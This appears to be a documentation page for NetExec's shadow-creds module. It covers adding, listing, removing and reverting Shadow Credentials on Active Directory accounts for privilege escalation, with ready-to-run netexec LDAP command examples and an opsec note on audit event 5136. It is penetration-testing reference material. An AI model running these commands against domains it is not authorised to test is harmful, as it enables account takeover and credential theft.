# `shadow-creds`

> List, add, inspect, remove, clear, backup, or revert Shadow Credentials on a user or computer

<p class="nxc-badges"><span class="nxc-badge nb-cred">Any cred</span> <span class="nxc-badge nb-ph-privilege-escalation">Privesc</span> <span class="nxc-badge nb-cat">Privilege Escalation</span> <span class="nxc-badge nb-proto">ldap</span></p>

| | |
|---|---|
| **Access tier** | You have a valid credential (domain or local, non-admin) |
| **Phase** | :material-arrow-up-bold-box: Privilege escalation / abuse |
| **Protocols** | `ldap` |
| **Requires** | `valid-cred`, `write-msds-keycredentiallink` |
| **Produces** | <span class="nxc-badge nb-prod">config change</span> <span class="nxc-badge nb-prod-hot">tickets</span> |

!!! warning "Extra prerequisite"

    On top of the access tier above, this needs **write rights on msDS-KeyCredentialLink**.

!!! tip "When to use it"

    Manage Shadow Credentials on a user or computer. Backup/revert exist so the original attribute value can be restored.

!!! note "Opsec / footprint"

    Writes msDS-KeyCredentialLink on the target (audit event 5136). ACTIONs include list, add, remove, clear, backup, revert.

??? note "Module options (`-o KEY=value`)"

    ```text
    TARGET      sAMAccountName of the target user or computer (for example, TARGET=user or TARGET=DESKTOP-123456$)
    ACTION      Action to perform: list, add, info, remove, clear, backup, or revert (default: list); clear removes all KeyCredentials
    DEVICE_ID   KeyCredential device ID; required for info and remove
    JSONFILE    JSON backup path; required for revert and optional for backup

    Examples:
    netexec ldap <dc> -u <user> -p <password> -M shadow-creds -o TARGET=DESKTOP-123456$ ACTION=list
    netexec ldap <dc> -u <user> -p <password> -M shadow-creds -o TARGET=DESKTOP-123456$ ACTION=add
    netexec ldap <dc> -u <user> -p <password> -M shadow-creds -o TARGET=DESKTOP-123456$ ACTION=info DEVICE_ID=<guid>
    netexec ldap <dc> -u <user> -p <password> -M shadow-creds -o TARGET=DESKTOP-123456$ ACTION=remove DEVICE_ID=<guid>
    netexec ldap <dc> -u <user> -p <password> -M shadow-creds -o TARGET=DESKTOP-123456$ ACTION=clear
    netexec ldap <dc> -u <user> -p <password> -M shadow-creds -o TARGET=DESKTOP-123456$ ACTION=backup JSONFILE=shadow-creds.json
    netexec ldap <dc> -u <user> -p <password> -M shadow-creds -o TARGET=DESKTOP-123456$ ACTION=revert JSONFILE=shadow-creds.json
    ```

## Usage

```bash
nxc ldap <target> -u <user> -p <pass> -M shadow-creds
```

## See also

[`ldap` protocol](../protocols/ldap.md) · [Methodology / kill-chain](../methodology/index.md)

---

<small>Source: `nxc/modules/shadow-creds.py` (249 lines)</small>
